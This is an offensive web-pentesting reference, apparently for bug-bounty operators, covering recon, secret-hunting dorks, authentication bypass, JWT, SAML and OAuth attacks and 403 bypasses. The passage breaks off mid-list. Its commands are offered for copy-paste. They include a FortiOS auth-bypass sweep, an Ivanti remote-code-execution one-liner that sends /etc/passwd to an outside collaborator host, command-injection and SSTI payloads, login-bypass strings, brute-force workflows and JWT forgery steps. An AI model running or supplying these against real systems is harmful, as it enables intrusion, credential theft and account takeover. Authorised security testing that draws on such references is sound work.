# Web Recon, Authentication & Access-Control Reference

Operator-focused reference covering the full pre-exploitation chain on web targets: reconnaissance & dorking, JavaScript analysis, authentication attacks (improper auth, JWT, SAML, OAuth, SSO/Auth0), broken access control (BAC/IDOR), 403/401 bypass, registration/ATO bugs, and parameter/JSON fuzzing. Read this when starting recon on a new target, when probing an auth flow or token, or when hunting cross-boundary access (IDOR/BFLA/mass-assignment). All payloads, tool commands, and CVEs are preserved verbatim for copy-paste use.

## Contents

- **Reconnaissance** — subdomain/API enum, one-liners, WAF/origin discovery, fingerprinting, fuzzing, big-scope orgs
- **Information Disclosure — Dorking** — Google/GitHub/Shodan dorks
- **Client-Side — JavaScript Analysis** — static + dynamic JS mining
- **Improper Authentication** — auth-bypass tricks, login injection, default creds, logic flaws, token scope
- **JWT Security** — triage, signature/secret/header/algorithm attacks
- **SAML Authentication** — signature stripping, comment injection, SSRF, provisioning
- **OAuth 2.0** — roles, grants, ATO attack surface, testing checklist
- **Custom SSO Logins / Auth0 Misconfigurations**
- **Broken Access Control (BAC)** — cross-boundary, IDs, mass assignment, BFLA
- **IDOR** — workflow, techniques checklist, unpredictable-ID leaking, UUID reference
- **403 / 401 Bypass** — tools, header-name, URL-path payloads
- **Registration & ATO Bugs** — email manipulation, password reset, JWT/XSS/CSRF ATO, MFA/OTP bypass
- **Parameters — Manual Testing** — automation + per-parameter injection payloads
- **JSON Request Testing** — auth/login fuzz cheat sheet

---

# Reconnaissance — Core Workflow

## Subdomain Enumeration
- Tools: `subfinder`, `amass`, `findomain`, OneForAll, SubEnum, AutoSubRecon, reconraptor, subfalcon, submonit88r, BBOT.
- **Gotcha:** do NOT pipe raw enum output (amass/subfinder/findomain) directly into httpx/httprobe. Resolve DNS FIRST with `puredns` or `shuffledns` to drop dead/wildcard records.
- **Horizontal enum** (find IP space / sibling orgs): ASN via `bgp.he.net` → IP ranges via `whois` → PTR reverse DNS → favicon-hash search on Shodan → acquisition/related-domain research.
- **Vertical enum**:
  - Passive: subfinder (multi-API), censys, virustotal, GitHub, Shodan.
  - Active: `puredns` DNS brute, permutation wordlists, Google Analytics ID correlation, TLS cert SAN inspection, CSP-header host extraction, JS/source scraping.
- Then: recursive enum (multi-level), permutation testing, web-probe + crawl with `gospider`, consolidate + filter.

## API Recon
- Find docs:
  - Swagger → `/openapi.json`; wordlist `SecLists/Discovery/Web-Content/swagger.txt`
  - GraphQL → introspection → `get-graphql-schema` (prisma-labs)
  - Manual dork → `site:target.tld intitle:api | developer`
- Find APIs:
```
site:target.tld inurl:api
intitle:"index of" "api.yaml" site:target.tld
intitle:"index of" intext:"apikey.txt" site:target.tld
allintext:"API_SECRET*" ext:env | ext:yml site:target.tld
```
- Enumerate endpoints/methods: httparchive apiroutes wordlist (assetnote), `ffuf` (POST data fuzzing), `kiterunner`.

## Recon One-Liners & Quick Wins
```bash
# Grep emails/PII from a URL list
grep -E -o '\b[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\b' urls.txt

# Extract endpoints from a JS file
cat FILE.js | grep -oh "\"\/[a-zA-Z0-9_/?=&]*\"" | sed -e 's/^"//' -e 's/"$//' | sort -u

# CIDR + Org info from host list
for HOST in $(cat HOSTS.txt); do dig a $HOST +short | while read ip; do whois $ip | grep -e "CIDR\|Organization"; done; done | uniq

# Prototype-pollution sweep (subfinder→httpx→page-fetch)
subfinder -d HOST -all -silent | httpx -silent -threads 300 | anew -q FILE.txt \
  && sed 's/$/\/?__proto__[testparam]=exploit/' FILE.txt \
  | page-fetch -j 'window.testparam == "exploit"? "[VULNERABLE]":"[NOT VULNERABLE]"' | grep "VULNERABLE"

# Sitemap SQLi (time-based) sweep
cat urls.txt | httpx -silent -path 'sitemap.xml?offset=1%3bSELECT%20IF((8303%3E8302)%2cSLEEP(10)%2c2356)%23' -rt -timeout 20 -mrt '>10'

# FortiOS auth bypass CVE-2022-40684
ffuf -w "host_list.txt:URL" -u "https://URL/api/v2/cmdb/system/admin/admin" -X PUT \
  -H 'User-Agent: Report Runner' -H 'Content-Type: application/json' \
  -H 'Forwarded: for="[127.0.0.1]:8000";by="[127.0.0.1]:9000";' \
  -d '{"ssh-public-key1": "h4x0r"}' -mr "SSH" -r

# Ivanti/MobileIron CVE-2023-38035 unauth RCE PoC
python3 -c "from pyhessian.client import HessianProxy as H; H('https://TARGET:8443/mics/services/MICSLogService').uploadFileUsingFileInput({'command':'curl -X POST -d @/etc/passwd BURP-COLLAB-URL','isRoot':True}, None)"

# Quick port scan + fuzz pipeline
cat ips.txt | naabu -silent -tp 1000 -o top1k.txt
cat top1k.txt | grep -vE ':80|:443' | httpx -silent -fc 400,503,204,405 -o httpx.txt
cat httpx.txt | python3 dirsearch.py --stdin -e '*' -t 60 -w onelistforall.txt -i 200,301,302 -o report.txt
```
- Also referenced: CVE-2023-26256 PoC (aodsec).
- SSRF hunting: Burp **Autorize** + match-and-replace regex on URL params:
```
https?://(www\.)?[-a-zA-Z0-9@:%._\+~#=]{1,256}\.[a-zA-Z0-9()]{1,6}\b([-a-zA-Z0-9()@:%_\+.~#?&//=]*)
```

## WAF Bypass / Origin-IP Discovery
- **hakoriginfinder:** find ASN at `bgp.he.net/AS#####`, note IP range, then:
```bash
prips 93.184.216.0/24 | hakoriginfinder -h example.com
```
  A `MATCH` likely = origin IP → resend requests with original Host header to bypass WAF.
- **Netlas/Shodan/SecurityTrails:** filter `http.title:"My_target_title"` to surface exposed origin IPs.

## Fingerprinting Checklist
- [ ] `wafw00f <URL>` (or `nuclei -l urls.txt -t nuclei_templates/waf`)
- [ ] `Wappalyzer` → `python3 main.py analyze -u <URL>`
- [ ] `nuclei --list targets.txt -it nuclei-templates/technologies`
- [ ] `CMSmap` for CMS detect + pentest
- [ ] Port scan: `naabu -list subs.txt -p - -exclude-ports 80,443,8080,22,25 -o result.txt`
- [ ] `s3scanner --endpoint-url https://sfo2.digitaloceanspaces.com scan --bucket my-bucket`
- [ ] AEM Hacking → `0ang3el/aem-hacker`
- [ ] Zone transfer → hackertarget.com/zone-transfer
- Port-scan tooling: masscan, naabu, jfscan, `uncover` (Shodan/Censys/Fofa: `uncover -q "test.com" -e censys,fofa,shodan`).
```bash
# masscan one-host (resolve→scan all ports)
masscan -p1-65535 $(dig +short $strip|grep -oE "\b([0-9]{1,3}\.){3}[0-9]{1,3}\b"|head -1) --max-rate 1000

# masscan→nmap version scan via jfscan
cat hosts.txt | jfscan -p 0-65535 --nmap --nmap-options="-sV"
```
- **Credential brute workflow:** Masscan (`-oG`) → Nmap `-sV` re-scan → Brutespray:
```bash
python brutespray.py --file nmap.gnmap -U user.txt -P pass.txt --threads 5 --hosts 5
python Eyewitness.py --prepend-https -f domains.lst --all-protocols --headless
```

## Fuzzing Tips
- **Hash/encode the wordlist** (some apps name files by md5/sha/base64):
```bash
cat common.txt | while read w; do echo -n "$w" | base64 | tee -a base64-wordlist.txt; done
cat wordlist.txt | while read w; do echo -n "$w" | md5sum | cut -d ' ' -f1 | tee -a MD5-Hashs.txt; done
ffuf -w MD5-Hashs.txt:/W1 -w extensions.txt:/W2 -u "https://example.com/path/W1.W2" -mc 200
```
  After a 200, mine params with arjun/ParamSpider (e.g. `...md5hash.php?cmd=`).
- **ffuf path-trick / 403-bypass variants** (wordlist `bbFuzzing.txt`):
```bash
ffuf -u target.com/FUZZ -H "Host: 127.0.0.1" -w bbFuzzing.txt
ffuf -u target.com/%3B/FUZZ/ -w bbFuzzing.txt
ffuf -u target.com/..%3B/FUZZ/ -w bbFuzzing.txt
ffuf -u target.com/FUZZ..%2f -w bbFuzzing.txt
ffuf -u target.com/FUZZ%09 -w bbFuzzing.txt        # also %23 %00 %20 %2520
ffuf -u target.com/..%3B/..%3B/FUZZ/ -w bbFuzzing.txt
ffuf -u target.com/%2e/FUZZ/ -w bbFuzzing.txt
ffuf -u target.com/%0AFUZZ -w bbFuzzing.txt         # also %0D %0D%0A
ffuf -u target.com/%u002e%u002e/%u002e%u002e/FUZZ -w bbFuzzing.txt
ffuf -u target.com/FUZZ/.git/config -w bbFuzzing.txt
ffuf -u target.com/FUZZ/.env -w bbFuzzing.txt
ffuf -u target.com/FUZZ -recursive -e .asp,.aspx,.ashx,.jsp,.jspx,.php,.js,.json,.bak,.bkp,.conf,.txt,.py,.zip,.old
# IIS+ASP cookieless / INDEX_ALLOCATION tricks:
ffuf -u target.com/(A(ABCD))/FUZZ
ffuf -u target.com/bin::$INDEX_ALLOCATION/FUZZ.dll -e .asp,.aspx,.ashx,.dll
```

## Big-Scope Orgs
- Subdomain: `bbot -t ebay.com -f subdomain-enum` (recommended).
- Reverse WHOIS: whoxy.com.
- VHost discovery (Burp Intruder / ffuf / gobuster):
```bash
ffuf -w namelist.txt -u http://10.129.184.109 -H "HOST: FUZZ.inlanefreight.htb"
gobuster vhost -u http://10.129.118.153 -w namelist.txt -p pattern --exclude-length 301 -t 10
```
- ASN mapping → bgp.he.net; expand IPs with `prips`; brute Host header across IPs:
```bash
for i in $(cat ips); do ffuf -w subs -u https://$i -H 'Host: FUZZ' -of csv -o $i.csv; done
```
- Build custom URL corpus → fuzz:
```bash
cat subs.txt | gau | sort -u >> urls
cat domains | httpx | katana | sort -u >> urls
cat urls | rush -j10 "python3 LinkFinder/linkfinder.py -o cli -i {} | sort -u >> output"
cat urls output | tr "/" "\n" | sort -u   # mine words for wordlists
```
- Wildcard dorking: `site:*yahoo.*`, `site:*<atlassian.*>*`. Bing: `ip:127.0.0.1`, `inbody:example`, `instreamset:(title url):example`.

---

# Information Disclosure — Dorking

## Google Dorks (replace `[TARGET]`)
```
# Config files
site:[TARGET] ext:xml|ext:conf|ext:cnf|ext:reg|ext:inf|ext:rdp|ext:cfg|ext:txt|ext:ora|ext:env|ext:ini
# DB files
site:[TARGET] ext:sql|ext:db|ext:dbf|ext:mdb|ext:sql.gz|ext:db.gz
# Backups
site:[TARGET] ext:bkf|ext:bkp|ext:bak|ext:old|ext:backup
# .git folder
inurl:"/.git" [TARGET] -site:github.com
# SQL errors
site:[TARGET] AND (intext:"sql syntax near"|intext:"syntax error has occurred"|intext:"Warning: mysql_connect()"|intext:"Warning: pg_connect()")
# PHP errors / phpinfo
site:[TARGET] AND ("PHP Parse error"|"PHP Warning"|"PHP Error")
ext:php intitle:phpinfo "published by the PHP Group"
intitle:"phpinfo()" | inurl:/phpmyadmin/ | inurl:server-status
# Login / open-redirect / Struts
site:[TARGET] AND (inurl:signup|inurl:login|inurl:register|intitle:Signup)
site:[TARGET] AND (inurl:redir|inurl:url|inurl:redirect|inurl:return|inurl:next|inurl:dest|inurl:src=http|inurl:r=http)
site:[TARGET] AND (ext:action|ext:struts|ext:do)
# WordPress secrets
site:[TARGET] inurl:wp-config.php intext:DB_PASSWORD
site:[TARGET] intitle:"Index of" wp-admin
# /proc leaks
inurl:/proc/self/cwd ; inurl:/proc/self/environ
# CGI creds
inurl:/cgi-bin/ + intext:"User ID" + intext:"Password"
```
- **Cloud buckets:** `intext:[TARGET] AND (site:s3.amazonaws.com | site:s3-external-1.amazonaws.com)` (+ per-region and `s3.dualstack.<region>` variants); `site:"blob.core.windows.net" intext:[TARGET]` (Azure); `site:"storage.googleapis.com" intext:[TARGET]` (GCP); `site:"digitaloceanspaces.com" [TARGET]`.
- **DevOps secrets:** `site:"dev.azure.com" AND intext:secret|password|apikey`; git providers `site:github.com|gitlab.com|bitbucket.org [TARGET]`.
- **Paste/code sites:** dork across pastebin, ghostbin, jsfiddle, codepen, repl.it, trello, scribd, npmjs etc. `AND "[TARGET]"`.
- **Juicy single hits:** `intitle:index.of id_rsa -id_rsa.pub`, `intitle:"Index of /" ".ssh"`, `filetype:env intext:DB_USERNAME`, `inurl:.env|filetype:.env|ext:env`, `intitle:"index of" "config.yml"`, `filetype:xls inurl:"email.xls"`, `intext:"ArcGIS REST Services Directory"`.
- **Find BB/VDP programs:** `inurl:security.txt`, `inurl:/.well-known/security ext:txt -hackerone -bugcrowd`, `"powered by bugcrowd" -site:bugcrowd.com`, `"submit vulnerability report"`, `intext:"we take security very seriously"`, `inurl:"bug bounty" and intext:"$" and inurl:/security`.
- Big `site:[TARGET] <keyword>` list for secrets: `password, dbpassword, secret, api_key, access_token, private_key, aws_secret, slack_token, gh_token, client_secret, x-api-key, .npmrc _auth, filename:.htpasswd, filename:id_rsa, filename:.env, filename:settings.py SECRET_KEY, "https://hooks.slack.com/services/"` and many more (full key-grep list).

## GitHub Dorks
- Keywords: `pass, pwd, secret, key, private, credentials, dbpassword, token`.
- Org/user scoped:
```
org:lemonade-hq (token: OR pass: OR secret: OR api_key: OR access_token:)
"paypal" language:python password NOT sandbox.paypal NOT api.paypal NOT test
org:bugcrowd https://
user:orwagodfather linkedin
```
- Helpers: vsec7.github.io, lopseg dork-helper.

## Shodan Dorks
```
ssl:"<cert CN>"
ssl.cert.subject.CN:"<host>" -http.title:"<title>"
"X-Jenkins" "Set-Cookie: JSESSIONID" http.title:"Dashboard"
port:"11211" product:"Memcached"
"MongoDB Server Information" port:27017 -authentication
mysql port:"3306"
port:"9200" all:"elastic indices"
port:5432 PostgreSQL
proftpd port:21
org:"xx" 200 http.favicon.hash:1428702434
```
- Extra: PII leaks via image EXIF/URLs are a known disclosure source.

---

# Client-Side — JavaScript Analysis

## Static Analysis
**1. Gather JS files** — Burp Proxy HTTP-history filter to `.js` → copy URLs → `js.txt` → `wget -i js.txt`; or:
```bash
katana -list targets.txt -jc | grep "\.js$" | sort -u | tee JS.txt
cat targets.txt | gau | grep "\.js$" | sort -u | tee JS2.txt
nuclei -l JS.txt -t ~/nuclei-templates/exposures/ -o js_exposures.txt
cat Js_urls.txt | Mantra
```

**2. Identify endpoints**
```bash
python linkfinder.py -i 'js/*' -o result.html   # or -o cli
# Angular/AngularJS endpoint one-liner
curl -s URL | grep -Po "(?<=(\"|'|\`))\/[a-zA-Z0-9_?&=\/\-\#\.]*(?=(\"|'|\`))" | sort -u
```
- Browser bookmarklet to dump all paths from loaded scripts (fetches each `script.src`, regex-matches quoted `/paths`, prints set). Tools: `jsluice`, `endext`, `xnLinkFinder`, FindSomething Chrome extension.
- Method: pick ≥10 endpoints (esp. with IDs), spot naming conventions (`get`/`update`), mutate to discover hidden endpoints; prioritize payments/admin; extract `"quoted"` strings to fuzz more paths.

**3. Detect secrets**
```bash
./trufflehog filesystem ~/Downloads/js --no-verification --include-detectors="all"
# regex grep across downloaded *.js
grep -rE "aws_access_key|aws_secret_key|api key|passwd|heroku|slack|firebase|swagger|secret|config|admin|.env|ssh key|.git|access key|oauth_token|smtp|GTM-" *.js
```
- Burp: `JSMiner` extension; PortSwigger BChecks (Certain-leaks-checker.bcheck).

**4. Outdated libs** — RetireJS Chrome extension; then search exploits at security.snyk.io.

## Dynamic Analysis (DevTools console)
```javascript
monitor(FUNCTION);                       // log calls
// hook a function that sends JSON
var old = FUNCTION;
FUNCTION = function(ar){ console.log("called: " + JSON.stringify(ar)); return old(ar); };
// monitor/debug getters & setters
monitor(location.__lookupGetter__("hash"));
debug(location.__lookupSetter__("hash"));
$("").datepicker();                      // locate a function's source
```
- **DOM breakpoints:** right-click element → Break on → attribute modification / subtree modification (catches DOM-XSS sinks).
- Note: analyzing JS can lead to RCE (chaining leaked endpoints/secrets).

---

# Improper Authentication

## Quick Auth-Bypass Tricks
- Read HTML comments (scroll right/down) for hidden creds or logic hints.
- Email injection / trust tricks:
```
yourname@wearehackerone.com
yourname@bugcrowd.com
lol@company.com@burpcollaboratorpayload.com
```
- Try **direct access** to restricted pages (forced browsing).
- **Omit parameters** — send none or only one of username/password.
- **PHP type-juggling / array errors** on login:
```
user[]=a&pwd=b
user=a&pwd[]=b
user[]=a&pwd[]=b
```
- **Switch Content-Type to JSON** and send JSON values (including bool `true`). If POST is rejected, try the **JSON body with a GET request** + `Content-Type: application/json`.
- **Node.js / mysqljs parsing bypass** (`password[password]=1` → query becomes `password=password=1`, always true):
```
password[password]=1
{"password":{"password":1}}   # JSON form
```
  - Still need a **valid username**. Fix server-side via `mysql.createConnection({... "stringifyObjects":true})`.

## Login Injection Auth-Bypass Payloads
- **SQL** / **NoSQL**: see HackTricks `sql-login-bypass` and `nosql-injection#basic-authentication-bypass`.
- **XPath injection** bypass:
```
' or '1'='1
' or ''='
' or 1]%00
' or /* or '
' or "a" or '
' or 1 or '
' or true() or '
'or string-length(name(.))<10 or'
'or contains(name,'adm') or'
'or contains(.,'adm') or'
'or position()=2 or'
admin' or '
admin' or '1'='2
```
- **LDAP injection** bypass:
```
*
*)(&
*)(|(&
pwd)
*)(|(*
*))%00
admin)(&)
pwd
admin)(!(&(|
pwd))
admin))(|(|
```

## Default Credentials
- Sources: DefaultCreds-cheat-sheet (ihebski), phenoelit dpl, SecLists `default-passwords.csv`, WordList-Compendium, cirt.net/passwords, many-passwords.
- Common combos: `root/admin/password`, tech name, default user + one of those passwords.
- Generate target-specific wordlist with crunch:
```bash
crunch 4 6 0123456789ABCDEF -o crunch1.txt          # length 4-6 over hex alphabet
crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha # length 4, charset mixalpha
# @ lower  , upper  % numeric  ^ special(+space)
crunch 6 8 -t ,@@^^%%
```

## Logic / Flow Bypass Patterns
- **Improper Microsoft SSO**: app leaked internal responses on every request during SSO redirect (content-length >40,000 bytes). Tamper `302 Found` → `200 OK` and **delete the `Location` header** → access whole app.
- **Auth type → Null**: a `type`/`scode` attr selected hash mode (md5=2). Setting to `1` enabled cleartext; setting password to **empty value** allowed login to any account with username + blank password.
- **PrivEsc via response manipulation**: study login in Burp, understand role handling, use Match&Replace on `role/ID/status code/true/false`, e.g. `lol@sso.com → lol@gmail.com`.
- **Subdomain takeover → auth bypass** (UBNT): SSO sets cookie `domain=.ubnt.com`; unclaimed subdomain (`ping.ubnt.com → cloudfront`) is claimed by attacker → logged-in `*.ubnt.com` user visits it → session cookies leak to attacker.
- **Refresh-token endpoint ATO**: `/refresh/tokenlogin` took valid auth token (header) + `username` (body). **Delete `Authorization` header + change `username`** → returns valid token for any user (anonymous → any user).
- **Remember-Me**: test cookie for static/predictable value, reuse after logout/long duration → ATO.
- **CMS portlet access (Liferay)**: change `p_p_id` to `58` to reach hidden login/`Create Account` portlet → self-register into internal app. New versions use portlet names — change name instead.

## Other Checks
- Username enumeration via login behavior; missing `Secure`/`HttpOnly` on session token; autocomplete enabled on password forms (`autocomplete="false"`).
- **Weak password policy** wherever password is set (change/reset/register): allows simple pw, brute force, password/email change without confirmation, token/password in URL, GraphQL many attempts in one request, missing auth on sensitive requests.
- Admin panels: default creds, admin-approval bypass.

## Token Scope / Validation (TikTok $12k chain)
- Account recovery exposed phone/email via `/tiktok_username/`, `/safe_verify/`, `/available_ways/` using an overly-permissive **"not login token"**.
- Password reset SMS bypass by **omitting the `code` parameter**.
- Reused **verify token** (from 2FA setup) to unlink phone/email → ATO.
- `/email/update/` accepted the not-login token instead of a session ID + spoofed codes → link attacker email → reset.
- `/verification_manage/` misconfig issued valid verify token for any account unauthenticated; 30-second OTP window → email change + 2FA bypass.

---

# JWT Security

## Triage Quick Wins
- Run jwt_tool all-tests, then dump/replay a captured token:
```bash
python3 jwt_tool.py -M at -t "https://api.example.com/api/v1/user/<id>" -rh "Authorization: Bearer eyJhbG..."
python3 jwt_tool.py -Q "jwttool_<hash>"   # replay specific stored request
```
- [ ] **Required?** Remove token → does response change? If not, JWT may not be the authz mechanism.
- [ ] **Checked?** Delete last chars of signature → error/different/same. If page is **same**, signature is NOT verified → tamper payload claims.
- [ ] **Persistent?** Replay same token after logout / 24h → never-expires = immortal token (report).
- [ ] **Origin?** Token first seen from client side → signing key is client-accessible; hunt for it.
- [ ] **Claim order?** Tamper a reflected claim (e.g. image URL/text) leaving signature intact (`jwt_tool [token] -T`). If processed → claims handled before/without signature check.
- **Sensitive data exposure**: decode payload for PII / secrets (no signing needed).

## Signature-Verification Flaws
- **Accept arbitrary / tampered signature** — change `username`→`admin`, leave sig; if accepted, not verified.
- **Null signature (CVE-2020-28042)** — delete signature entirely:
```bash
python3 jwt_tool.py JWT_HERE -X n
```
- Root cause: dev mixed `decode()` (no verify) with `verify()`, or disabled verification for testing.

## Secret-Key Attacks (HMAC)
- **Crack HMAC secret** → forge anything (critical). Hashcat mode 16500:
```bash
hashcat -a 0 -m 16500 jwt.txt rockyou.txt
hashcat -a 0 -m 16500 jwt.txt passlist.txt -r rules/best64.rule
hashcat -a 3 -m 16500 jwt.txt ?u?l?l?l?l?l?l?l -i --increment-min=6
hashcat -a 0 -m 16500 jwt.txt rockyou.txt --show   # show cracked key
python3 jwt_tool.py <JWT> -C -d secrets.txt              # jwt_tool dict crack
```
  - Then forge with jwt.io or `jwt_tool ... -p "<secret>"`. (JWT-Heartbreaker Burp plugin flags weak keys.)
- **RSA Key Confusion / public-key recovery (CVE-2016-5431)** — find public key at:
```
/.well-known/jwks.json   /jwks.json   /openid/connect/jwks.json   /api/keys   /api/v1/keys
```
```bash
python3 jwt_tool.py JWT_HERE -X k -pk my_public.pem   # verify/forge; -V to match key
```

## Header Parameter Injection
**`jwk` (embedded key) — CVE-2018-0114:** `python3 jwt_tool.py JWT_HERE -X i`. In Burp JWT Editor: generate RSA key → edit payload → Attack → **Embedded JWK**. Or generate key + embed `n`/`e`:
```bash
openssl genrsa -out keypair.pem 2048
openssl rsa -in keypair.pem -pubout -out publickey.crt
openssl pkcs8 -topk8 -inform PEM -outform PEM -nocrypt -in keypair.pem -out pkcs8.key
```
```js
// recover n,e from keypair for jwt.io forge
const NodeRSA=require('node-rsa'),fs=require('fs');
const key=new NodeRSA(fs.readFileSync("keypair.pem"));
const p=key.exportKey('components-public');
console.log('n:',p.n.toString("hex"),'e:',p.e.toString(16));
```

**`jku` (JWK Set URL):** point `jku` to attacker-hosted JWKS containing your public key.
```bash
openssl genrsa -out keypair.pem 2048
openssl rsa -in keypair.pem -pubout -out publickey.crt
```
- Burp method: New RSA Key → host JWKS `{"keys":[{...your n/e/kid...}]}` on exploit server → set JWT header `kid` to your JWK's kid + add `jku` pointing to it → Sign with **Don't modify header** → access admin.

**`kid` (Key ID):**
- **Path traversal** → force HMAC with known key file:
```json
{"kid":"../../../../../../../dev/null","alg":"HS256"}
```
  Burp: symmetric key `k=AA==` (base64 null byte) and sign. Or jwt_tool:
```bash
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../../../../../../../dev/null" -S hs256 -p ""
python3 jwt_tool.py -I -hc kid -hv "path/to/file" -S hs256 -p "<file contents>"   # use any web-root file (css/js) as key
```
- **SQLi in `kid`** (kid used in `SELECT key FROM keys WHERE key='...'`):
```
{"alg":"HS256","typ":"JWT","kid":"xxxx' UNION SELECT 'aaa"}   # then sign with 'aaa'
python3 jwt_tool.py <JWT> -I -pc name -pv "admin' ORDER BY 1--" -S hs256 -k public.pem
```
- **Command injection in `kid`** (kid used in shell):
```
kid: key.crt; whoami && python -m SimpleHTTPServer 1337 &
/root/res/keys/secret7.key; cd /root/res/keys/ && python -m SimpleHTTPServer 1337&
```
  - Reveal key: if `"kid":"key/12345"`, request `/key/12345` and `/key/12345.pem`.

**`x5u` / `x5c` (X.509 URL / cert):** supply attacker cert to verify token.
```bash
openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout attacker.key -out attacker.crt
openssl x509 -pubkey -noout -in attacker.crt > publicKey.pem      # for x5u; set x5u: http://attacker/attacker.crt
# x5c: extract n,e and build header
openssl x509 -in attacker.crt -text
echo "<n>" | sed 's/://g' | base64 | tr '\n' ' ' | sed 's/ //g;s/=//g'   # n -> b64
echo "<e>" | base64 | sed 's/=//g'                                        # e -> b64
cat attacker.crt | tr '\n' ' ' | sed 's/ //g'                             # x5c value (strip BEGIN/END)
echo -n $(openssl x509 -in attacker.crt -fingerprint -noout) | sed 's/SHA1 Fingerprint=//g;s/://g' | base64 | sed 's/=//g'  # x5t (== kid)
```
- CVE-2017-2800 / CVE-2018-2633 relate to x5u/x5c. `cty` header: if sig bypassed, set `cty: text/xml` / `application/x-java-serialized-object` → XXE/deser vectors. `x5t` == cert thumbprint, equivalent to `kid`.

## Algorithm Confusion
| Algorithm | Sign with | Verify with |
|---|---|---|
| Asymmetric (RSA) | Private key | Public key |
| Symmetric (HMAC) | Shared secret | Shared secret |

- **`none` algorithm (CVE-2015-9235)** — set `alg` to `none`/`None`/`NONE`/`nOnE`, empty signature:
```bash
python3 jwt_tool.py JWT_HERE -X a
```
- **RS256→HS256 confusion** — server uses RSA public key as HMAC secret. Get public key, sign with it as HMAC:
```bash
openssl s_client -connect example.com:443 2>&1 </dev/null | sed -n '/-----BEGIN/,/-----END/p' > certificatechain.pem
openssl x509 -pubkey -in certificatechain.pem -noout > pubkey.pem
python3 jwt_tool.py <JWT> -S hs256 -k pubkey.pem
```
  - Burp: use JOSEPH ext "Key confusion attack", load PEM. Works only if app supports both algs.
- **Algorithm confusion with exposed key**: copy JWK from `/jwks.json` → Burp New RSA Key → Copy Public Key as PEM → base64 it → New Symmetric Key with `k`=that base64 → set `alg:HS256`, payload `sub:administrator` → Sign with symmetric key.
- **Algorithm confusion, NO exposed key** — brute-force `n` from two tokens:
```bash
docker run --rm -it portswigger/sig2n <token1> <token2>   # rsa_sign2n / jwt_forgery.py
```
  - Test each forged X.509 token against `/my-account`; 200 = correct key. Then symmetric key `k`=that key, `alg:HS256`, `sub:administrator`, Sign.

## Misc JWT Attacks
- **`exp` abuse**: token lasting >24h / never expiring; check server enforces `exp`. Replay after expiry; `jwt_tool -R` reads timestamps. Try editing `exp`.
- **Cross-service relay / missing-`aud`**: token issued by a shared JWT service may be accepted by another client of that service. Sign up at sibling client with same email, replay token at target.
- **`jti` replay**: if JTI max length is small (e.g. 0001–9999), `0001` and `10001` collide — replay possible.
- **Example token reuse**: backend didn't check token was minted for it — accepted Microsoft's sample id_token with valid signature → access internal endpoints.
- **ATO from IDOR**: login with wrong password leaked `user_id` in response; create 2nd account, swap its `user_id` into your JWT at jwt.io → log into victim account.

---

# SAML Authentication

## Flow
User requests resource → SP redirects to IdP → user authenticates → IdP returns `SAMLResponse` → posted to SP → session created.

## Vulnerabilities
- **Signature stripping** — remove the digital signature from the assertion, then tamper attributes (e.g. change email) undetected.
- **Comment injection (XSW-adjacent)** — XML comments inside signed data get stripped during parsing; inject to alter the parsed value, e.g. `admin<!--1-->@libcurl.so` parses as `admin@...` / a different value than what was signed.
- **PySAML2 SSRF** — manipulate the `ds:Reference` URI field to point at an internal/external URL → SSRF.
- **CVE-2021-21239 (xmlsec1)** — sign SAMLResponse with attacker-controlled cert; xmlsec1 trusts the embedded key without validating it against the configured cert.
- **Auth bypass via provisioning** — configure a SAML/IdP with the victim's email, create an account in the IdP, get a session impersonating the victim (misconfigured/auto user provisioning).
- Tooling: `xmlsec1` for re-signing.

---

# OAuth 2.0

## Roles & Parameters
- **Resource Owner** (user), **User-Agent** (browser/app), **Resource Server**, **Client Application**, **Authorization Server** (e.g. accounts provider).
- Params: `client_id`/`client_secret`, `response_type` (code/token), `scope`, `redirect_uri`, `state` (CSRF), `grant_type`, `code`, `access_token`, `refresh_token`.

## Grant Types
- **Authorization Code** — confidential clients; token exchanged on back-channel (server-to-server). Most secure for auth.
- **Authorization Code + PKCE**.
- **Client Credentials** — machine-to-machine, no user.
- **Resource Owner Password Credentials**.
- **Implicit** — token in URL fragment; prone to token leakage/replay.
- OAuth repurposed as authentication ("Sign in with Google") almost always uses Authorization Code.

## OAuth → ATO Attack Surface

**redirect_uri whitelist bypass** (steal `code`/token):
```
target.com.attacker.com          # subdomain/suffix
target.com/../../evil.com        # path traversal
redirect_uri=...%0d%0a / %09 / @ # CRLF, tab, @-confusion
IDN homograph (Unicode lookalikes)
```
- **response_mode manipulation**: `query` → `fragment` (or `form_post`) to leak code where the server can't see it / to XSS-exfiltrate auto-submitted forms.

**Parameter manipulation:**
- Host-header / `Referer` / `Origin` domain injection to bypass redirect validation.
- **Scope abuse**: drop `email` from scope, or inject admin email → priv-esc / bypass.
- **IDOR**: change user-id param in the OAuth request to access another account.

**Token / code exploitation:**
- **Access-token reuse** across applications when not bound to client_id/origin.
- Authorization code flaws: reuse, brute-force, cross-app validity, long expiry, **not bound to client**.
- Refresh-token weak validation/binding.
- **Direct token endpoint**: brute `client_secret` / insufficient validation in token exchange.
- File-extension trick: append `.json`/`.xml` to OAuth endpoint to dump tokens in response.

**Injection in OAuth params (`client_id`, `scope`, `redirect_uri`, `state`):**
- XSS in OAuth endpoints/error pages (e.g. ORY Hydra `oauth2/fallbacks/error`).
- **SSTI in scope** → RCE: `${T(java.lang.Runtime).getRuntime().exec("cmd")}`.

**CSRF / linking:**
- **Missing/static/predictable `state`** → CSRF.
- **Forced OAuth profile linking** — link attacker's social profile to victim account without consent.
- **CSWSH / WebSocket**, **postMessage** access-token theft when `X-Frame-Options` missing.
- **Referrer leakage** — `code`/`state` leak via `Referer` (screenshot viewers, support pages — many Rockstar reports).

**Pre-Account-Takeover chain:**
1. Register account with **victim's email + attacker password**.
2. Victim later registers/logs in via OAuth.
3. OAuth links to the pre-existing account.
4. Attacker retains access → ATO.

## Testing Checklist
- [ ] Test with `prompt=none` to minimize victim interaction.
- [ ] Verify `state` present + unique (CSRF).
- [ ] Check token binding to client_id + origin.
- [ ] Test authorization-code lifespan + single-use/reusability + cross-app validity.
- [ ] Fuzz every param for injection (XSS/SSTI/SQLi).
- [ ] Run full redirect_uri bypass matrix.
- [ ] Test refresh-token validity + scope limits.
- [ ] Race conditions: simultaneous requests against the OAuth exchange.

---

# Custom SSO Logins (Okta-style)

- **Root cause**: SSO provider skips **email verification** during user creation.
- **Attack flow:**
  1. Create an organization on the target platform.
  2. Invite the victim's email address.
